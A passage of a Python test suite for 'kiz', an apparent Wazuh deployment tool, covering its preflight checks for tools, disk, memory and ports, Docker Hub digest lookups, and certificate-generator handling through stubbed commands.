        (self.root / "bin" / "docker").write_text((self.root / "bin" / "docker").read_text().replace(
            '"images --no-trunc")', '"images --no-trunc") echo "Cannot connect" >&2; exit 1 ;;\n  "never")'))
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("could not list", r.stderr)

    def test_a_pin_kiz_cannot_read_removes_nothing(self):
        # without the digest, every image would look old: the running ones included
        (self.root / "versions.env").write_text("WAZUH_VERSION=4.14.10\nWAZUH_MANAGER_IMAGE=wazuh/wazuh-manager:4.14.10\n")
        self.images([("wazuh/wazuh-manager", "<none>", "sha256:new1", "sha256:" + "a" * 64)])
        r = self.run_it()
        self.assertEqual(self.removed(), [])

class KizSendsWazuhsOldFilesToUpdateTest(KizCliBase):
    MANAGER_CONF, DASH_CONF, OFFICIAL_MANAGER = KizCliTest.MANAGER_CONF, KizCliTest.DASH_CONF, KizCliTest.OFFICIAL_MANAGER
    _manager_conf, _wazuh_dashboard_conf = KizCliTest._manager_conf, KizCliTest._wazuh_dashboard_conf

    def test_starting_with_wazuhs_files_of_another_version_says_to_run_kiz_update(self):
        # a new kiz pulled by hand before ./kiz update: ./kiz starts nothing and says what fixes it
        self._installed()
        self._manager_conf(self.OFFICIAL_MANAGER)
        vendor = self.root / "vendor" / "wazuh-docker" / "single-node"
        (vendor / "docker-compose.yml").write_text("".join(f"    image: wazuh/{c}:4.14.8\n"
                                                           for c in ("wazuh-manager", "wazuh-indexer", "wazuh-dashboard")))
        r = self.kiz("start")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("./kiz update", r.stderr)
        self.assertNotIn("not automated", r.stderr)

    def test_wazuhs_files_newer_than_versions_env_say_wazuh_does_not_go_back(self):
        self._installed()
        self._manager_conf(self.OFFICIAL_MANAGER)
        vendor = self.root / "vendor" / "wazuh-docker" / "single-node"
        (vendor / "docker-compose.yml").write_text("".join(f"    image: wazuh/{c}:9.0.0\n"
                                                           for c in ("wazuh-manager", "wazuh-indexer", "wazuh-dashboard")))
        r = self.kiz("start")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("older", r.stderr)
        self.assertNotIn("Run ./kiz update", r.stderr)

class PreflightTest(unittest.TestCase):
    """scripts/preflight.sh: ./kiz install first lists what is missing and the commands to install it."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        (self.root / "scripts").mkdir()
        shutil.copy(REPO / "scripts" / "preflight.sh", self.root / "scripts" / "preflight.sh")
        copy_ui_lib(self.root)
        self.bin = self.root / "bin"
        self.bin.mkdir()
        # only the basics: a tool is "installed" when the test puts it into bin/
        for tool in ["bash", "awk", "sed", "grep", "sort", "head", "cat", "tr", "uname", "id", "dirname"]:
            (self.bin / tool).symlink_to(shutil.which(tool))
        self.proc = self.root / "proc"
        (self.proc / "sys" / "vm").mkdir(parents=True)
        self.etc = self.root / "etc"
        self.etc.mkdir()
        self.set_os("ubuntu")
        self.set_memory_gb(16)
        self.set_max_map_count(262144)
        self.set_free_disk_gb(500)
        for tool in ["git", "openssl", "curl"]:
            self.install(tool, "#!/usr/bin/env bash\n")
        self.install("docker", DOCKER_STUB)

    def install(self, tool, body):
        (self.bin / tool).write_text(body)
        (self.bin / tool).chmod(0o755)

    def uninstall(self, tool):
        (self.bin / tool).unlink()

    def set_os(self, name):
        (self.etc / "os-release").write_text(OS_RELEASE[name])

    def set_memory_gb(self, gb):
        (self.proc / "meminfo").write_text(f"MemTotal: {int(gb * 1024 * 1024)} kB\n")

    def set_max_map_count(self, n):
        (self.proc / "sys" / "vm" / "max_map_count").write_text(f"{n}\n")

    def set_free_disk_gb(self, gb, total=1000, source="/dev/sda1", fail=False, mount="/", other=None):
        # logs the folder asked about; GiB as df -Pk counts them. other=(folder, free, total): that folder's own disk
        rows = {"*": f"{source} {int(total * 1024 * 1024)} 1 {int(gb * 1024 * 1024)} 1% {mount}"}
        if other:
            rows[other[0]] = f"/dev/sdb {int(other[2] * 1024 * 1024)} 1 {int(other[1] * 1024 * 1024)} 1% {other[0]}"
        cases = "".join(f"  {k if k == '*' else repr(k)}) echo '{v}' ;;\n" for k, v in rows.items() if k != "*")
        self.install("df", "#!/usr/bin/env bash\necho \"$*\" >> \"$(dirname \"$0\")/../df.log\"\n"
                     "echo 'Filesystem 1024-blocks Used Available Capacity Mounted on'\n"
                     f"case \"${{@: -1}}\" in\n{cases}  *) echo '{rows['*']}' ;;\nesac\n"
                     + ("exit 1\n" if fail else ""))

    def disk_row(self, r):
        rows = [l for l in r.stdout.splitlines() if re.match(r"\s*\[(ok|!|x)\]\s+Disk\s", l)]
        self.assertEqual(len(rows), 1, r.stdout)
        return rows[0]

    def run_it(self, **env):
        env = {"PATH": str(self.bin), "HOME": str(self.root), "USER": "alice",
               "KIZ_PREFLIGHT_PROC": str(self.proc), "KIZ_PREFLIGHT_ETC": str(self.etc), **env}
        return subprocess.run(["/bin/bash", str(self.root / "scripts" / "preflight.sh")], capture_output=True,
                              text=True, env=env, cwd=self.root, timeout=30)

    def test_everything_ready_passes_without_commands(self):
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertNotIn("[x]", r.stdout)
        self.assertNotIn("sudo", r.stdout)

    def test_on_update_only_the_problems_are_listed(self):
        # ./kiz update runs it every time: a list of [ok] lines would say the same thing every time
        r = self.run_it_args("update")
        self.assertEqual((r.returncode, r.stdout), (0, ""))
        self.set_memory_gb(4)
        r = self.run_it_args("update")
        self.assertIn("[!]", r.stdout)
        self.assertNotIn("[ok]", r.stdout)
        self.assertIn("[ok]", self.run_it().stdout)          # ./kiz install, once: the whole list

    def run_it_args(self, *args, **more):
        env = {"PATH": str(self.bin), "HOME": str(self.root), "USER": "alice",
               "KIZ_PREFLIGHT_PROC": str(self.proc), "KIZ_PREFLIGHT_ETC": str(self.etc), **more}
        return subprocess.run(["/bin/bash", str(self.root / "scripts" / "preflight.sh"), *args], capture_output=True,
                              text=True, env=env, cwd=self.root, timeout=30)

    def test_it_offers_the_command_it_was_run_from(self):
        self.uninstall("git")
        for args, again in (((), "./kiz install"), (("update",), "./kiz update")):
            with self.subTest(args=args):
                r = subprocess.run(["/bin/bash", str(self.root / "scripts" / "preflight.sh"), *args],
                                   capture_output=True, text=True, cwd=self.root, timeout=30,
                                   env={"PATH": str(self.bin), "HOME": str(self.root), "USER": "alice",
                                        "KIZ_PREFLIGHT_PROC": str(self.proc), "KIZ_PREFLIGHT_ETC": str(self.etc)})
                self.assertEqual(r.returncode, 1)
                self.assertIn(f"Then run again:  {again}\n", r.stdout)

    def test_missing_tools_are_listed_with_the_commands_for_ubuntu(self):
        self.uninstall("docker")
        self.uninstall("git")
        r = self.run_it()
        self.assertEqual(r.returncode, 1)
        self.assertRegex(r.stdout, r"\[x\] +Docker Engine +not installed")
        self.assertRegex(r.stdout, r"\[x\] +git +not installed")
        self.assertRegex(r.stdout, r"\[ok\] +openssl")
        self.assertIn("Ubuntu 24.04.1 LTS", r.stdout)
        self.assertIn("sudo apt-get install -y docker.io docker-compose-v2 git\n", r.stdout)
        self.assertIn('sudo usermod -aG docker "$USER"', r.stdout)
        self.assertIn("./kiz install", r.stdout)

    def test_rhel_family_gets_dockers_repository_and_dnf(self):
        self.set_os("rocky")
        self.uninstall("docker")
        r = self.run_it()
        self.assertEqual(r.returncode, 1)
        self.assertIn("https://download.docker.com/linux/centos/docker-ce.repo", r.stdout)
        self.assertIn("sudo dnf install -y docker-ce docker-ce-cli containerd.io docker-buildx-plugin docker-compose-plugin",
                      r.stdout)
        self.assertIn("sudo systemctl enable --now docker", r.stdout)

    def test_debian_gets_dockers_repository(self):
        self.set_os("debian")
        self.uninstall("docker")
        r = self.run_it()
        self.assertIn("https://download.docker.com/linux/debian", r.stdout)
        self.assertIn("docker-compose-plugin", r.stdout)

    def test_docker_without_permission_says_to_join_the_group(self):
        r = self.run_it(DOCKER_STATE="denied")
        self.assertEqual(r.returncode, 1)
        self.assertIn('sudo usermod -aG docker "$USER"', r.stdout)
        self.assertIn("log out", r.stdout)
        self.assertNotIn("apt-get", r.stdout)

    def test_docker_not_running_says_how_to_start_it(self):
        r = self.run_it(DOCKER_STATE="down")
        self.assertEqual(r.returncode, 1)
        self.assertIn("sudo systemctl enable --now docker", r.stdout)

    def test_old_compose_is_listed(self):
        r = self.run_it(COMPOSE_VERSION="2.20.2")
        self.assertEqual(r.returncode, 1)
        self.assertRegex(r.stdout, r"\[x\] +Docker Compose +2\.20\.2")

    def test_max_map_count_explains_why_and_asks_the_user_to_run_it(self):
        self.set_max_map_count(65530)
        r = self.run_it()
        self.assertEqual(r.returncode, 1)
        self.assertRegex(r.stdout, r"\[x\] +vm.max_map_count +65530")
        self.assertIn("Wazuh", r.stdout)
        self.assertIn("sudo sysctl -w vm.max_map_count=262144", r.stdout)
        self.assertIn("/etc/sysctl.d/99-kiz.conf", r.stdout)

    def docker_from(self, package):
        # dpkg-query -W -f=... <package>: "install ok installed" only for the package Docker came from
        self.install("dpkg-query", f'#!/usr/bin/env bash\n[[ "${{@: -1}}" == {package} ]] && echo "install ok installed"\n')

    def test_missing_compose_with_dockers_own_packages_adds_only_the_plugin(self):
        self.docker_from("docker-ce")
        r = self.run_it(COMPOSE_VERSION="none")
        self.assertEqual(r.returncode, 1)
        self.assertIn("sudo apt-get install -y docker-compose-plugin\n", r.stdout)
        self.assertNotIn("docker.io", r.stdout)

    def test_missing_compose_with_ubuntus_packages_adds_only_the_plugin(self):
        self.docker_from("docker.io")
        r = self.run_it(COMPOSE_VERSION="none")
        self.assertIn("sudo apt-get install -y docker-compose-v2\n", r.stdout)
        self.assertNotIn("docker.io ", r.stdout)

    def test_missing_compose_on_rhel_adds_only_the_plugin(self):
        self.set_os("rocky")
        r = self.run_it(COMPOSE_VERSION="none")
        self.assertIn("sudo dnf install -y docker-compose-plugin\n", r.stdout)
        self.assertNotIn("docker-ce ", r.stdout)

    def test_old_buildx_is_listed_with_the_update(self):
        # Compose 5 refuses to build with buildx older than 0.17.0: without this check it fails at step 5
        self.docker_from("docker-ce")
        r = self.run_it(COMPOSE_VERSION="5.6.1", BUILDX_VERSION="0.12.1")
        self.assertEqual(r.returncode, 1)
        self.assertRegex(r.stdout, r"\[x\] +Docker Buildx +0\.12\.1")
        self.assertIn("sudo apt-get install -y docker-buildx-plugin\n", r.stdout)

    def test_missing_buildx_with_ubuntus_packages(self):
        self.docker_from("docker.io")
        r = self.run_it(COMPOSE_VERSION="5.6.1", BUILDX_VERSION="none")
        self.assertRegex(r.stdout, r"\[x\] +Docker Buildx +not installed")
        self.assertIn("sudo apt-get install -y docker-buildx\n", r.stdout)

    def test_compose_2_does_not_need_buildx(self):
        r = self.run_it(COMPOSE_VERSION="2.27.0", BUILDX_VERSION="none")
        self.assertEqual(r.returncode, 0, r.stdout)

    def test_colors_say_how_much_each_line_matters(self):
        self.uninstall("git")
        self.set_memory_gb(4)
        r = self.run_it(CLICOLOR_FORCE="1")   # as on a terminal
        self.assertIn(f"{GREEN}[ok]", r.stdout)
        self.assertIn(f"{RED}[x]", r.stdout)
        self.assertIn(f"{YELLOW}[!]", r.stdout)
        self.assertIn(f"{CYAN}sudo apt-get install -y git", r.stdout)   # a command to run

    def test_no_colors_when_not_a_terminal_or_with_no_color(self):
        self.uninstall("git")
        for env in ({}, {"CLICOLOR_FORCE": "1", "NO_COLOR": "1"}):
            r = self.run_it(**env)
            self.assertNotIn("\033[", r.stdout + r.stderr)

    def listening(self, *ports):
        lines = "".join(f"echo 'LISTEN 0 4096 0.0.0.0:{p} 0.0.0.0:*'\n" for p in ports)
        self.install("ss", f"#!/usr/bin/env bash\n{lines}")

    def test_a_port_another_program_uses_is_listed(self):
        # otherwise step 6 stops with "port is already allocated"
        self.listening(22, 5491)
        r = self.run_it()
        self.assertEqual(r.returncode, 1)
        self.assertRegex(r.stdout, r"\[x\] +Port 5491 +in use by another program")
        self.assertIn("sudo ss -ltnp 'sport = :5491'", r.stdout)
        self.assertIn("KIZ_ZABBIX_WEB_PORT", r.stdout)

    def test_a_program_on_the_old_enrollment_port_is_no_matter(self):
        # kiz server publishes no 1515 (each agent connects with a key from kiz)
        self.listening(1515)
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertNotIn("1515", r.stdout)

    def test_another_program_on_another_address_of_the_same_port_is_fine(self):
        # kiz's screens listen on 127.0.0.1 only: a program on 192.0.2.1:5491 does not collide
        self.install("ss", "#!/usr/bin/env bash\necho 'LISTEN 0 4096 192.0.2.1:5491 0.0.0.0:*'\n")
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stdout)

    def test_a_program_on_all_addresses_collides(self):
        for addr in ("0.0.0.0", "[::]", "*", "127.0.0.1"):
            with self.subTest(addr=addr):
                self.install("ss", f"#!/usr/bin/env bash\necho 'LISTEN 0 4096 {addr}:5491 0.0.0.0:*'\n")
                r = self.run_it()
                self.assertRegex(r.stdout, r"\[x\] +Port 5491")

    def test_agent_ports_compare_addresses_like_compose_reads_them(self):
        # KIZ_AGENT_LISTEN from .env: quotes and IPv6 brackets as Compose accepts them
        cases = [('"127.0.0.1"', "127.0.0.1", True), ("[::1]", "[::1]", True), ("[::1]", "127.0.0.1", False),
                 ("0.0.0.0", "[::1]", False), ("0.0.0.0", "192.0.2.1", True), ("[::]", "192.0.2.1", True)]
        for listen, other, clash in cases:
            with self.subTest(listen=listen, other=other):
                (self.root / ".env").write_text(f"KIZ_AGENT_LISTEN={listen}\n")
                self.install("ss", f"#!/usr/bin/env bash\necho 'LISTEN 0 4096 {other}:10051 0.0.0.0:*'\n")
                r = self.run_it()
                if clash:
                    self.assertRegex(r.stdout, r"\[x\] +Port 10051")
                else:
                    self.assertNotIn("Port 10051", r.stdout)

    def test_the_targets_certificate_and_values_ports_are_checked_where_kiz_otlp_listen_puts_them(self):
        """kiz's CA (9000) and the targets' values (4318) listen on KIZ_OTLP_LISTEN (127.0.0.1 unless set), not where
        the agents' ports do: a Linux kiz server does not open them before a target uses them."""
        for port in (9000, 4318):
            with self.subTest(port=port):
                self.install("ss", f"#!/usr/bin/env bash\necho 'LISTEN 0 4096 192.0.2.1:{port} 0.0.0.0:*'\n")
                (self.root / ".env").write_text("KIZ_AGENT_LISTEN=0.0.0.0\n")
                r = self.run_it()
                self.assertNotIn(f"Port {port}", r.stdout)
                (self.root / ".env").write_text("KIZ_AGENT_LISTEN=0.0.0.0\nKIZ_OTLP_LISTEN=0.0.0.0\n")
                r = self.run_it()
                self.assertRegex(r.stdout, rf"\[x\] +Port {port}")

    def test_a_taken_ca_or_values_port_is_named_with_the_env_key_that_moves_it(self):
        for port, key in ((9000, "KIZ_CA_PORT"), (4318, "KIZ_OTLP_PORT")):
            with self.subTest(port=port):
                (self.root / ".env").write_text("")
                self.install("ss", f"#!/usr/bin/env bash\necho 'LISTEN 0 4096 127.0.0.1:{port} 0.0.0.0:*'\n")
                r = self.run_it()
                self.assertRegex(r.stdout, rf"\[x\] +Port {port}")
                self.assertIn(f"add {key}=<free port> to .env", r.stdout)
                # moved: the old port is free for kiz, the new one is the one checked
                (self.root / ".env").write_text(f"{key}=1{port}\n")
                r = self.run_it()
                self.assertNotIn(f"Port {port} ", r.stdout)
                self.assertRegex(r.stdout, rf"Ports .*\b1{port}\b")
                # and a program on the new port is a stop too, named with the same key
                self.install("ss", f"#!/usr/bin/env bash\necho 'LISTEN 0 4096 127.0.0.1:1{port} 0.0.0.0:*'\n")
                r = self.run_it()
                self.assertNotEqual(r.returncode, 0)
                self.assertRegex(r.stdout, rf"\[x\] +Port 1{port}")
                self.assertIn(f"add {key}=<free port> to .env", r.stdout)

    def test_ports_kiz_itself_uses_are_fine_on_a_re_run(self):
        self.listening(5491, 5490, 10051, 1514, 1515)
        # Docker shows consecutive ports as a range: 1514-1515->1514-1515/tcp
        r = self.run_it(KIZ_PORTS="127.0.0.1:5491->8080/tcp, 127.0.0.1:5490->8090/tcp\n0.0.0.0:10051->10051/tcp\n"
                                  "0.0.0.0:1514-1515->1514-1515/tcp, 127.0.0.1:55000->55000/tcp")
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertRegex(r.stdout, r"\[ok\] +Ports")

    def test_little_memory_or_disk_is_a_warning_only(self):
        self.set_memory_gb(4)
        self.set_free_disk_gb(10)
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stdout)
        self.assertRegex(r.stdout, r"\[!\] +Memory +4 GB")
        self.assertRegex(r.stdout, r"\[!\] +Disk +1000 GB, 10 GB free")

    # Wazuh's vulnerability detection keeps a 10 GB database and unpacks about 9 GB more at each start: a 40 GB disk
    # filled up (dev EC2, 2026-11-27); on 64 GB it peaked at 38 GB used

    def test_a_disk_smaller_than_64_gb_is_named_with_why(self):
        for mode in ("install", "update"):
            with self.subTest(mode):
                self.set_free_disk_gb(45, total=40)     # room enough for either: only the size is short
                r = self.run_it_args(mode)
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
                row = self.disk_row(r)
                self.assertRegex(row, r"^\s*\[!\] +Disk +40 GB, 45 GB free \(kiz needs a 64 GB disk: Wazuh")
                self.assertNotIn("GB free:", row)

    def test_a_64_gb_disk_as_its_filesystem_shows_it_is_enough(self):
        # EC2's 64 GB disk is a 61 GB filesystem (2026-11-27): no warning at each update for that
        self.set_free_disk_gb(33, total=61)
        r = self.run_it_args("update")
        self.assertEqual((r.returncode, r.stdout), (0, ""), r.stderr)

    def test_a_small_and_full_disk_says_both(self):
        self.set_free_disk_gb(5, total=40)
        row = self.disk_row(self.run_it_args("update"))
        self.assertIn("64 GB disk", row)
        self.assertIn("10 GB free", row)

    def test_install_wants_room_for_kiz_and_wazuh_s_unpacking(self):
        self.set_free_disk_gb(39.9, total=64)
        r = self.run_it_args("install")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertRegex(self.disk_row(r), r"^\s*\[!\] +Disk +64 GB, 39 GB free \(kiz needs 40 GB free: Wazuh")
        self.set_free_disk_gb(40, total=64)
        r = self.run_it_args("install")
        self.assertRegex(self.disk_row(r), r"^\s*\[ok\] +Disk +64 GB, 40 GB free$")

    def test_install_again_on_a_kiz_server_wants_only_room_for_the_unpacking(self):
        # kiz's images and data are there already: they took the room the first install wanted (dev EC2: 29 GB free)
        self.set_free_disk_gb(29, total=61)
        r = self.run_it_args("install", KIZ_CONTAINERS="c1\nc2")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertRegex(self.disk_row(r), r"^\s*\[ok\] +Disk +61 GB, 29 GB free$")
        self.set_free_disk_gb(9, total=61)
        self.assertIn("kiz needs 10 GB free", self.disk_row(self.run_it_args("install", KIZ_CONTAINERS="c1")))

    def test_an_installed_kiz_server_with_room_for_the_unpacking_says_nothing(self):
        # the dev EC2 now: 64 GB, 33 GB free once kiz runs
        self.set_free_disk_gb(33, total=64)
        r = self.run_it_args("update")
        self.assertEqual((r.returncode, r.stdout, r.stderr), (0, "", ""))
        self.set_free_disk_gb(10, total=64)                 # just enough
        self.assertEqual(self.run_it_args("update").stdout, "")

    def test_an_installed_kiz_server_without_room_for_the_unpacking_is_warned(self):
        self.set_free_disk_gb(9.9, total=64)
        r = self.run_it_args("update")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertRegex(self.disk_row(r), r"^\s*\[!\] +Disk +64 GB, 9 GB free \(kiz needs 10 GB free: Wazuh")

    def test_the_disk_measured_is_the_one_docker_keeps_its_data_on(self):
        # kiz's images and Wazuh's volumes live in Docker's data-root, not in the kiz folder
        self.set_free_disk_gb(500)
        r = self.run_it_args("install", DOCKER_ROOT="/data/docker")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual((self.root / "df.log").read_text().splitlines()[0].split(), ["-Pk", "--", "/data/docker"])
        (self.root / "df.log").unlink()
        self.run_it_args("install", DOCKER_ROOT="")        # Docker did not say: this folder
        self.assertEqual((self.root / "df.log").read_text().splitlines()[0].split(), ["-Pk", "--", "."])

    def test_containerd_s_image_store_on_its_own_disk_is_measured_too(self):
        # Docker 29 keeps images in /var/lib/containerd (the dev EC2's build stopped there when the disk was full)
        store = self.root / "containerd"
        store.mkdir()
        self.set_free_disk_gb(500, other=(str(store), 4, 100))
        r = self.run_it_args("update", KIZ_PREFLIGHT_CONTAINERD=str(store))
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertRegex(self.disk_row(r), r"^\s*\[!\] +Disk +100 GB, 4 GB free \(kiz needs 10 GB free")
        self.assertIn(str(store), self.disk_row(r))       # which disk

    def test_a_percent_sign_in_the_mount_s_name_is_not_taken_for_the_usage(self):
        self.set_free_disk_gb(4, total=100, mount="/mnt/Docker data 95%")
        r = self.run_it_args("update")
        self.assertRegex(self.disk_row(r), r"^\s*\[!\] +Disk +100 GB, 4 GB free")

    def test_a_64_gb_disk_as_its_maker_counts_it_is_enough(self):
        # 64 * 10^9 bytes is 59.6 GiB, less after formatting
        self.set_free_disk_gb(30, total=58)
        self.assertEqual(self.run_it_args("update").stdout, "")

    def test_a_disk_df_cannot_read_is_said_so_and_not_as_0_gb(self):
        for kw in ({"fail": True}, {"source": "//nas/share with space"}):
            with self.subTest(kw):
                self.set_free_disk_gb(500, **kw)
                r = self.run_it_args("update")
                self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
                if "fail" in kw:
                    row = self.disk_row(r)
                    self.assertIn("could not read", row)
                    self.assertNotRegex(row, r"(?<![0-9])0 GB")
                else:
                    self.assertEqual(r.stdout, "")           # read right: 1000 GB, 500 GB free



CERTS = ["root-ca.pem", "root-ca.key", "admin.pem", "admin-key.pem", "wazuh.indexer.pem", "wazuh.indexer-key.pem",
         "wazuh.manager.pem", "wazuh.manager-key.pem", "wazuh.dashboard.pem", "wazuh.dashboard-key.pem",
         "root-ca-manager.pem", "root-ca-manager.key"]

# docker stub for the Wazuh certificate generator. "run --rm generator" writes the files and makes the
# folder read-only like the real one; "--entrypoint chown" gives a folder back to the user (as root would).
CERTS_DOCKER_STUB = """#!/usr/bin/env bash
# reading the official file is the real Compose's (it changes nothing): not a call the tests count
if [[ "$1" == compose && " $* " == *" config --format json "* ]]; then
  echo "docker $*" >> "$CALLS.config"
  exec "$REAL_DOCKER" "$@"
fi
echo "docker $*" >> "$CALLS"
certs="$PWD/config/wazuh_indexer_ssl_certs"
case "$*" in
  *"--entrypoint chown"*)
    [[ "$*" == *"-f $KIZ_CERTS_IMAGE_YML "* ]] && grep -q 'image: ${KIZ_CERTS_IMAGE:?' "$KIZ_CERTS_IMAGE_YML" &&
      echo "chown with $KIZ_CERTS_IMAGE" >> "$CALLS"
    chmod 700 "$certs" ;;
  *"run --rm generator"*)
    [[ "$*" == *"-f $KIZ_CERTS_IMAGE_YML "* ]] && grep -q 'image: ${KIZ_CERTS_IMAGE:?' "$KIZ_CERTS_IMAGE_YML" &&
      echo "generator with $KIZ_CERTS_IMAGE" >> "$CALLS"
    [[ -d "$certs" ]] && echo "folder existed before the generator" >> "$CALLS"
    echo "paths: $KIZ_CERTS_TOOL" >> "$CALLS"
    # kiz's settings over the official file, as compose reads them; then the generator's own download, through
    # what they put in place of curl
    args=("$@")
    for ((i = 0; i < ${#args[@]}; i++)); do
      [[ "${args[i]}" == -f && "${args[i+1]}" == */override.yml ]] || continue
      python3 - "${args[i+1]}" >> "$CALLS" <<'PY' || exit 1
import os, re, subprocess, sys, tempfile, hashlib
text = open(sys.argv[1]).read()
text = "\\n".join(l for l in text.splitlines() if not l.lstrip().startswith("#"))
def var(m):
    v = os.environ.get(m[1], "")
    if not v:
        sys.exit(f"compose: {m[1]} is not set")
    return v
text = re.sub(r"\\$\\{(KIZ_[A-Z_]+):\\?[^}]*\\}", var, text)
gen = re.search(r"^  generator:\\n((?:    .*\\n?|\\s*\\n)*)", text, re.M)[1]
if re.search(r"^    network_mode: none$", gen, re.M):
    print("generator without network")
if "entrypoint" in gen:
    print("entrypoint changed")
mounts = {}
for m in re.finditer(r"- type: bind\\n\\s+source: (\\S+)\\n\\s+target: (\\S+)\\n\\s+read_only: true\\n\\s+bind:\\n\\s+create_host_path: false", gen):
    mounts[m[2]] = m[1]
out = os.path.join(tempfile.mkdtemp(), "wazuh-certs-tool.sh")
r = subprocess.run([mounts["/usr/local/bin/curl"], "-fsL", "https://packages.wazuh.com/4.14/wazuh-certs-tool.sh", "-o", out],
                   env={**os.environ, "KIZ_CERTS_TOOL_IN": mounts["/kiz/wazuh-certs-tool.sh"]})
if r.returncode == 0:
    print("tool handed in: " + hashlib.sha256(open(out, "rb").read()).hexdigest())
PY
    done
    [[ -n "${GEN_FAIL:-}" ]] && exit 1
    mkdir -p "$certs"
    for f in """ + " ".join(CERTS) + """; do echo x > "$certs/$f"; done
    chmod 500 "$certs" ;;
esac
"""


class DockerHubDigestTest(unittest.TestCase):
    """scripts/lib/docker-hub.sh docker_hub_digest: the digest a Docker Hub tag points to now (./kiz update --dry-run,
    and the test that the certificate generator's pin is its tag's)."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        (self.root / "bin").mkdir()
        self.urls = self.root / "urls"
        (self.root / "bin" / "curl").write_text('#!/usr/bin/env bash\necho "${@: -1}" >> "$URLS"\n'
                                               'printf %s "${BODY-}"\nexit "${RC:-0}"\n')
        (self.root / "bin" / "curl").chmod(0o755)

    def lookup(self, ref, body="", rc=0):
        self.urls.unlink(missing_ok=True)
        # set -e without pipefail: the lookup does not count on its caller's (the real-tools test has none)
        r = subprocess.run(["bash", "-c", 'set -eu; source scripts/lib/docker-hub.sh; d="$(docker_hub_digest "$1")"; '
                            'printf "[%s]" "$d"', "_", ref], cwd=REPO, capture_output=True, text=True, timeout=30,
                           env={**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "URLS": str(self.urls),
                                "BODY": body, "RC": str(rc)})
        self.assertEqual(r.returncode, 0, r.stderr)   # a failed lookup does not end a set -e caller
        return r.stdout, self.urls.read_text().splitlines() if self.urls.exists() else []

    def test_the_tag_s_index_digest_not_an_architecture_s(self):
        body = json.dumps({"name": "0.0.5", "digest": "sha256:" + "1" * 64, "images": [
            {"architecture": "amd64", "digest": "sha256:" + "9" * 64}, {"architecture": "arm64", "digest": "sha256:" + "7" * 64}]})
        out, urls = self.lookup("wazuh/wazuh-certs-generator:0.0.5", body)
        self.assertEqual(out, f"[sha256:{'1' * 64}]")
        self.assertEqual(urls, ["https://hub.docker.com/v2/repositories/wazuh/wazuh-certs-generator/tags/0.0.5"])

    def test_an_official_image_is_looked_up_under_library(self):
        for ref, path in (("postgres:18.6", "library/postgres/tags/18.6"),
                          ("python:3.14.10-slim-trixie", "library/python/tags/3.14.10-slim-trixie"),
                          ("library/postgres:18.6", "library/postgres/tags/18.6"),
                          ("aquasec/trivy:0.76.1", "aquasec/trivy/tags/0.76.1")):
            with self.subTest(ref):
                _, urls = self.lookup(ref, json.dumps({"digest": "sha256:" + "1" * 64}))
                self.assertEqual(urls, [f"https://hub.docker.com/v2/repositories/{path}"])

    def test_an_answer_without_a_well_formed_digest_is_none(self):
        for case, body, rc in (("unreachable", "", 22), ("empty", "", 0), ("not json", "<html>", 0), ("no digest", "{}", 0),
                               ("null", '{"digest": null}', 0), ("a list", "[]", 0), ("short", '{"digest": "sha256:1"}', 0),
                               ("upper case", '{"digest": "sha256:' + "A" * 64 + '"}', 0),
                               ("another algorithm", '{"digest": "sha512:' + "1" * 128 + '"}', 0),
                               ("a newline in it", '{"digest": "sha256:' + "1" * 64 + '\\n"}', 0),
                               ("a number", '{"digest": 1}', 0),
                               ("a digest, then a failure", '{"digest": "sha256:' + "1" * 64 + '"}', 22)):
            with self.subTest(case):
                self.assertEqual(self.lookup("wazuh/wazuh-certs-generator:0.0.5", body, rc)[0], "[]")

    def test_a_reference_without_a_tag_is_not_looked_up(self):
        self.assertEqual(self.lookup("wazuh/wazuh-certs-generator", json.dumps({"digest": "sha256:" + "1" * 64})), ("[]", []))


class WazuhCertsGeneratorTest(unittest.TestCase):
    """scripts/lib/wazuh-docker.sh wazuh_certs_generator on its own (the real-network test calls it too): what is not
    a regular, readable file is read as naming nothing, at once, and does not end a set -e caller."""

    def test_what_is_not_a_readable_file_names_nothing(self):
        with tempfile.TemporaryDirectory() as tmp:
            fifo, folder, locked = Path(tmp) / "fifo.yml", Path(tmp) / "folder.yml", Path(tmp) / "locked.yml"
            os.mkfifo(fifo)   # nothing writes it: read, it would hang
            folder.mkdir()
            locked.write_text("services:\n  generator:\n    image: wazuh/wazuh-certs-generator:0.0.5\n")
            locked.chmod(0o000)
            for case, path in (("a fifo", fifo), ("a folder", folder), ("unreadable", locked), ("missing", Path(tmp) / "no.yml")):
                with self.subTest(case):
                    r = subprocess.run(["bash", "-c", 'set -eu; source scripts/lib/wazuh-docker.sh; '
                                        'i="$(wazuh_certs_generator "$1")"; printf "[%s]" "$i"', "_", str(path)],
                                       cwd=REPO, capture_output=True, text=True, timeout=20)
                    self.assertEqual((r.returncode, r.stdout), (0, "[]"), r.stderr)


class InstallCertsTest(unittest.TestCase):
    """scripts/install-certs.sh: the Wazuh certificates, made once and kept."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        (self.root / "scripts").mkdir()
        shutil.copy(REPO / "scripts" / "install-certs.sh", self.root / "scripts" / "install-certs.sh")
        copy_ui_lib(self.root)
        self.single = self.root / "vendor" / "wazuh-docker" / "single-node"
        (self.single / "config").mkdir(parents=True)
        self.certs = self.single / "config" / "wazuh_indexer_ssl_certs"
